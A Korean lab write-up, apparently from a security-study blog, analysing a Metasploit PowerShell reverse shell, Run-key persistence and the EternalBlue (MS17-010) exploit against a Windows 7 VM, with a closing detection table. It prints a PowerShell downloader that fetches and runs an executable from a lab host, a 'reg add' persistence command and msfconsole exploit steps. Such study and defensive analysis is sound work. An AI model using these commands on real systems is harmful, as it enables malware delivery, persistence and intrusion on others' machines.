---
layout: post
title: "Metasploit 기반 Windows 7 PowerShell 역방향 셸과 EternalBlue(MS17-010) 분석"
date: 2026-12-27 10:00:00 +0900
categories: [Network, Reversing, OS]
tags: [Windows 7, PowerShell, Reverse TCP, Metasploit, EternalBlue, MS17-010, SMBv1, Persistence]
---

# Metasploit 기반 Windows 7 PowerShell 역방향 셸, 이터널 블루 취약점 분석

## 1. 실습 개요

이번 실습에서는 원격 시스템에 접근하는 대표적인 공격 기법인 **Reverse TCP(역방향 TCP 연결)**와 **PowerShell 기반 역방향 셸(Reverse Shell)**의 동작 원리를 살펴보고, Windows SMB 서비스의 보안 취약점인 **EternalBlue(MS17-010)**를 함께 살펴본다.

**Reverse TCP**는 공격 대상 시스템이 외부의 특정 IP 주소와 포트로 TCP 연결을 먼저 요청하는 통신 방식이다. 일반적인 원격 접속처럼 외부에서 대상 시스템으로 직접 접속하는 대신, 대상 시스템이 공격자 측에서 대기 중인 리스너(Listener)에 연결을 생성한다. 이러한 특성 때문에 외부로 나가는 통신이 허용된 네트워크 환경에서 원격 셸을 확보하는 데 활용될 수 있다.

**PowerShell 역방향 셸**은 Windows에 기본 탑재된 PowerShell을 명령 실행 환경으로 활용해 역방향 TCP 연결을 구성하는 방식이다. 연결이 수립되면 공격자는 원격 시스템에서 전달되는 명령을 실행하고 그 결과를 전달받을 수 있다. 본 실습에서는 Kali Linux의 Metasploit을 활용해 Windows 7 환경에서 PowerShell 기반 역방향 셸이 연결되는 과정을 확인한다.

- Fileless 악성코드

악성코드가 PE파일로 존재하지 않고 코드로만 존재하여 메모리 또는 레지스트리에 등록되어 동작하는 악성코드이다. 파일리스 악성코드에는 문서에 악의적인 동작을 실시하는 메크로 및 스크립트를 삽입하여 유포하기 떄문에 초창기에는 백신 탐지에 어려움이 있었다. 

- *EternalBlue(MS17-010)**는 Windows의 SMBv1(Server Message Block version 1) 구현에서 발견된 보안 취약점이다. SMB는 네트워크를 통해 파일과 프린터 등의 자원을 공유하기 위한 프로토콜이며, MS17-010 보안 업데이트는 해당 취약점들을 해결하기 위해 배포되었다. 이 취약점 중 CVE-2017-0144는 특수하게 조작된 SMB 패킷을 통해 인증되지 않은 원격 공격자가 취약한 시스템에서 임의의 코드를 실행할 수 있는 원격 코드 실행(Remote Code Execution, RCE) 취약점이다.

EternalBlue는 취약한 SMB 서비스를 공격 경로로 활용한다는 점에서 PowerShell 기반 역방향 셸과 구분된다. 전자는 원격 코드 실행을 유발할 수 있는 취약점 및 공격 기법이며, 후자는 대상 시스템과 공격자 사이에 명령 실행 통신 경로를 구성하는 방식이다. 두 개념을 함께 이해하면 Windows 시스템의 취약한 네트워크 서비스가 원격 침해로 이어질 수 있는 과정과, 침해 이후 원격 명령 실행이 이루어지는 구조를 구분해 파악할 수 있다.

### 실습 환경

| 구분 | 관찰된 값 |
| --- | --- |
| 공격/리스너 시스템 | Kali Linux |
| Kali 주소 | 192.168.2.50 |
| 대상 시스템 | Windows 7 |
| 대상 주소 | 192.168.2.181 |
| 역방향 TCP 포트 | 4444 |
| 대상 OS 표시 | Windows 7 Ultimate, 빌드 7601, Service Pack 1 |
| 주요 도구 | Metasploit, Regshot, Process Explorer, HFS |

### 전체 흐름

1. Kali에서 PowerShell 기반 역방향 셸 페이로드 파일을 준비한다.
2. Metasploit의 핸들러가 Kali의 TCP 포트에서 연결을 기다린다.
3. Windows 7에서 배치 파일이 실행되고, 대상이 Kali로 역방향 연결을 맺는다.
4. 연결이 성립하면 Metasploit에 대상 Windows의 명령 셸 세션이 표시된다.
5. 별도로 레지스트리 Run 항목과 `C:\\putty.exe` 파일을 확인한다.
6. Windows를 재시작한 뒤 Process Explorer에서 `putty.exe`가 다시 나타나는지 관찰한다.
7. 별도의 화면에서는 MS17-010(EternalBlue) 실습을 수행해 추가 명령 셸 세션이 열린 것을 확인한다.

## 1.1 파워셀 악성코드 분석

1. PowerShell-1.bat 파일에 작성된 파워셀 악성코드를 분석한다. 

<img width="837" height="484" alt="image" src="https://github.com/user-attachments/assets/63afef45-6fb6-405e-b0b4-d617c93fe665" />


PowerShell-1.bat

```cpp
PowerShell (New-Object 
System.Net.WebClient).DonwloadFile("http://192.168.2.182/updater.exe", "c:/putty.exe");(New-Object -com Shell.Application).ShellExecute("c:/putty.exe");
```

192.168.2.182로부터 updater.exe 파일을 다운로드하여 C 드라이브에 putty.exe 이름으로 저장한다. 그리고 putty.exe를 실행한다.

2. procexp를 실행하고 Powrshell.bat을 실행항 후 프로세스 동작 관련 내용을 확인한다,.

<img width="248" height="146" alt="image" src="https://github.com/user-attachments/assets/30a06de1-25e7-4150-8fa6-cd6b7d41d0d4" />




3. C 드라이브에 다룬된 putty.exe를 확인하고 삭제한다.

## 1.3 wirehshark를 통한 원격서버 접속

<img width="1001" height="309" alt="image" src="https://github.com/user-attachments/assets/7f947705-0975-4375-a980-5ec6cff52dbd" />


TCP 연결을 실행하고 GET 메서드를 통해 updater.exe 파일을 요청하고 다운로드 하였다.

SysAnalyzer의 debug.log를 확인하여 다운로드한 putty.exe를 실행한것을 확인한다.

<img width="887" height="301" alt="image" src="https://github.com/user-attachments/assets/0ced6681-59ad-4429-8d4d-586d970f6154" />


C 드라이브에 다운로드한 putty.exe 파일을 다운로드하였기 때문에 dirwatch.log에도 기록된다.

<img width="1031" height="340" alt="image" src="https://github.com/user-attachments/assets/ff6c083f-b767-412c-a268-fa3440311128" />


## 2. Regshot을 이용한 변경 사항 비교

1. PowerShell-2.bat 파일에 작성된 파워셀 악성코드를 분석한다.

PowerShell-2.bat

<img width="1247" height="267" alt="image" src="https://github.com/user-attachments/assets/92889bcb-6cc3-42f7-8e24-8f3806a93760" />


reg add 윈도우 명령을 통해 C 드라이브에 putty.exe를 실행하는 레지스트리 키 값을 생성한다.

2. RegShot을 통해 레지스트리 1차 스냅샷을 찍는다

<img width="390" height="366" alt="image" src="https://github.com/user-attachments/assets/81b0fda7-62fc-46c1-8348-ad71b264946b" />


3. PowerShell-2.bat 파일을 실행한다.
4. Regshot을 통해 레지스트리 2차 스냅샷을 실행하고 비교한다.

<img width="1085" height="174" alt="image" src="https://github.com/user-attachments/assets/ae07bb83-0243-4d79-9a4e-9bb6c5661e78" />


5. 윈도우 레지스트리에 MalService 키값이 생성되었는지 확인한다. 

<img width="1243" height="431" alt="image" src="https://github.com/user-attachments/assets/a682bec0-8e12-4b96-aa49-025c82d65bb3" />


`HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run`

값의 데이터는 `cmd /c PowerShell ... ShellExecute('c:\\putty.exe')` 형태로 표시된다. 즉, Windows 로그인 시 Run 키가 명령을 실행하고, PowerShell과 COM 기반 ShellExecute를 거쳐 `C:\\putty.exe`를 시작하도록 구성한 흔적이다.

레지스트리 편집기 화면에서는 다음 위치의 `Malservice` 값이 확인된다.

<img width="851" height="185" alt="image" src="https://github.com/user-attachments/assets/2528d3b5-19d2-42bc-8579-c99382e3071b" />


Run 키는 Windows 로그인 시 등록된 프로그램을 자동 실행하는 위치이며, 여기에 등록되면 윈도우에서 로그온을 할때마다 서비스가 올라탈 수 있다.

이 동작은 MITRE ATT&CK의 T1547.001 - Registry Run Keys / Startup Folder에 해당하는 지속성 기법과 연결된다.

## 3. 재부팅 이후 지속성 확인

Windows 재시작 화면을 통해 재부팅 과정을 확인했다.

<img width="949" height="586" alt="image" src="https://github.com/user-attachments/assets/859271c2-f3a6-4347-84ee-81a55f18dea0" />


재시작 이후 Process Explorer 화면에서도 `putty.exe` 파일이 실행된다. 로그인 이후 자동 실행이 된것을 확인할 수 있다.

<img width="248" height="146" alt="image" src="https://github.com/user-attachments/assets/ee5b987d-6f3a-48a8-baae-5a692af5516b" />


## 4. PowerShell 역방향 셸 준비

1. Kali 에서 PowerShell-3.bat 파워쉘 악성코드 파일을 제작하고 WIndow7에 복사한다.
2. `cmd/windows/reverse_powershell` 유형의 페이로드를 준비하고, 콜백 주소를 `192.168.2.50`, 포트를 `4444`로 설정한다 . 

<img width="749" height="522" alt="image" src="https://github.com/user-attachments/assets/41a23dc0-bf5a-4a5e-ae29-674d9715302a" />


3. 이후 콘솔에서는 `multi/handler`를 사용하고 동일한 페이로드 유형과 리스너 주소·포트를 설정한 상태에서 역방향 TCP 연결을 기다린다.

<img width="248" height="146" alt="image" src="https://github.com/user-attachments/assets/ec2f9581-33c3-42bb-ada1-c4dddca90970" />


4. WIndow7에서 PowerShell-3.bat 파일을 실행한다.
  

5. kali에서 WIndow7이 Reverset TCP로 연결되었는지 확인한다.

 <img width="635" height="520" alt="image" src="https://github.com/user-attachments/assets/c1614d51-24bc-4705-aaca-0a14d71bd27f" />

6. Notepat++을 이용하여 PowerShell-3.bat 파일에 작성된 파워셀 코드를 확인한다.
   <img width="1092" height="669" alt="image" src="https://github.com/user-attachments/assets/bbb810e2-5d3d-4271-be8c-031ac6f5b783" />


화면에 기록된 PowerShell 스크립트의 핵심 동작은 다음과 같다.

- 숨김 창 및 프로필 미로드 옵션을 사용해 PowerShell을 시작한다.
- `System.Net.Sockets.TcpClient` 객체를 이용해 지정된 리스너에 TCP 연결을 요청한다.
- 대상에서 `cmd.exe` 프로세스를 시작한다.
- 표준 입력과 표준 출력을 리디렉션한다.
- TCP 스트림으로 수신한 데이터를 명령 셸의 입력으로 전달하고, 명령 셸의 출력을 다시 네트워크 스트림으로 전달한다.

즉, PowerShell 자체가 모든 명령을 처리하는 구조라기보다 PowerShell이 TCP 통신과 입출력 중계를 담당하고, 실제 명령 처리는 자식 `cmd.exe`가 수행하는 구조다.

이 흐름은 MITRE ATT&CK의 PowerShell 실행 기법인 T1059.001 - PowerShell과 관련된다.

## 5. SMB 취약점 MS17-010(EternalBlue) 이터널 블루 실습

**이터널블루(EternalBlue)**는 **Windows의 SMBv1(서버 메시지 블록 버전 1) 프로토콜 결함(대표적으로 CVE-2017-0144, MS17-010 계열 CVE-2017-0143~0148)을 노려 원격 코드 실행을 유발하는 익스플로잇 도구**로, **이터널블루 요약 페이지**에서 개요와 영향 범위를 확인할 수 있다. 미국 국가안보국(NSA)이 개발한 것으로 알려져 있으며, 2017년 4월 해커 그룹 Shadow Brokers가 유출·공개한 뒤 같은 해 5월 **워너크라이(WannaCry)** 랜섬웨어 확산의 핵심 통로로 쓰였다.

다음 두 화면은 앞의 PowerShell 역방향 셸과 구분해야 하는 별도의 실습이다. Metasploit 콘솔에서 Windows SMB의 MS17-010 관련 모듈을 선택하고 대상 `192.168.2.181`  에게 exploit을 실행한다.

대상 OS는 Windows 7 이고, smb protocl 취약점을 가지고 있는 os이다.

1. Kali에서 WIndow7으로 MS17-010 EternelBlue 취약점을 이용한 Reverset TCP 공격을 실행하여 악성파일을 유입시키고 실행한다.

```cpp
msfconsole -q
msf> use exploit/windows/smb/ms17_010_eternerblue
```
<img width="724" height="385" alt="image" src="https://github.com/user-attachments/assets/4cdd64cd-063e-4af7-bbc2-21a461a619d0" />

<img width="1476" height="728" alt="image" src="https://github.com/user-attachments/assets/953b6cdb-b059-40d2-acee-59b396001fd4" />


2. Reverset TCP 연결이 완료되었으면 다운로더로 동작하는 파워쉘 스크립트를 실행한다.

<img width="1077" height="361" alt="image" src="https://github.com/user-attachments/assets/864c849c-c866-40a3-aee5-5b832f5137a6" />


3. Window7에서 Porcexp를 실행하여 putty.exe가 동작하고 있는지 확인한다
   <img width="1028" height="92" alt="image" src="https://github.com/user-attachments/assets/758ebc7f-cf67-4de7-98cc-b977412a44e3" />


4. kali에서 reg add 윈도우 명령어를 통해 윈도우 레지스트리에 파워쉘 스크립트를 등록한다
<img width="1077" height="501" alt="image" src="https://github.com/user-attachments/assets/124c5aeb-9395-4ff1-ad79-8afba95ad026" />


5. Window7에서 윈도우 레지스트리에 Malservice 키값이 생성되었는지 확인한다.

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\currentVersion\Run\Malservice

<img width="1243" height="431" alt="image" src="https://github.com/user-attachments/assets/e21fa4e8-94bf-4f7e-9ed9-84465f73d990" />


6. 재부팅 후 putty.exe가 실행되는지 확인한다.

<img width="248" height="146" alt="image" src="https://github.com/user-attachments/assets/8f380e5e-d7ae-4c2b-8f00-64fbcac700ef" />


## 6. 보안 관점의 분석과 탐지 포인트

이번 화면에서 확인되는 주요 흔적은 다음과 같다.

| 관찰 지점 | 확인할 흔적 | 분석 의미 |
| --- | --- | --- |
| 레지스트리 | HKLM의 CurrentVersion\Run, 값 이름 Malservice | 로그인 자동 실행 지속성 |
| 파일 시스템 | C:\putty.exe | 실행 파일 생성·배치 여부 |
| 프로세스 | cmd.exe, powershell.exe, putty.exe | 비정상적인 부모-자식 프로세스 관계 |
| PowerShell | 숨김 실행 및 프로필 미로드 옵션 | 사용자에게 보이지 않는 스크립트 실행 가능성 |
| 네트워크 | 대상에서 192.168.2.50:4444로 향하는 TCP 연결 | 역방향 셸 통신 흔적 |
| 재부팅 이후 | 로그인 뒤 putty.exe 재등장 | Run 키 기반 지속성 여부 확인 |

실제 분석에서는 다음 자료를 함께 수집하는 것이 좋다.

- Run 키의 값 이름, 데이터, 마지막 수정 시각
- `C:\\putty.exe`의 SHA-256 해시, 디지털 서명, PE 메타데이터
- 프로세스 생성 시각, PID, PPID, 전체 명령줄
- 대상과 리스너 사이의 TCP 연결 기록
- 재부팅 전후의 Regshot 결과와 Process Explorer 프로세스 트리

특히 Regshot 결과의 `LEGACY_PROCEXP152` 항목은 Process Explorer 관련 드라이버 흔적일 가능성이 있으므로, 악성 페이로드가 만든 Run 키와 별도로 분류해야 한다.

## 7. 정리

이번 실습에서 확인한 핵심은 세 가지다.

1. **PowerShell 기반 역방향 셸:** Windows 7에서 PowerShell이 TCP 연결을 만들고, `cmd.exe`의 표준 입출력을 네트워크 스트림과 연결해 원격 명령 셸 세션을 제공한다.
2. **레지스트리 기반 지속성:** HKLM Run 키의 `Malservice` 값이 로그인 시 PowerShell을 거쳐 `C:\\putty.exe`를 실행하도록 구성되어 있다.
3. **재부팅 후 프로세스 확인:** 재시작 이후 Process Explorer에서 `putty.exe`가 다시 보이는 것을 확인했다. 다만 인과관계를 확정하려면 실행 시각과 부모 프로세스, 명령줄을 추가 대조해야 한다.

MS17-010 화면은 별도의 취약점 악용 실습으로, PowerShell 역방향 셸과 구분해 기록해야 한다. 또한 현재 자료는 프로세스 실행과 지속성을 보여주지만, 다른 프로세스의 메모리에 코드를 삽입하는 프로세스 인젝션 자체를 입증하지는 않는다.

## 부록. 기존 페이지에 기록된 실습 원본

아래 내용은 페이지에 저장되어 있던 원본 기록을 보존한 것이다. 분석·기록 목적의 참고 자료이며, 실습 환경 외부에서 실행하지 않는다.

## 레지스트리 Run 값 등록 기록

```
reg add HKEY_LOCAL_MACHINE\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v Malservice /t REG_SZ /d "cmd /c PowerShell (New-Object -com Shell.Application).ShellExecute('c:\\putty.exe');"
```

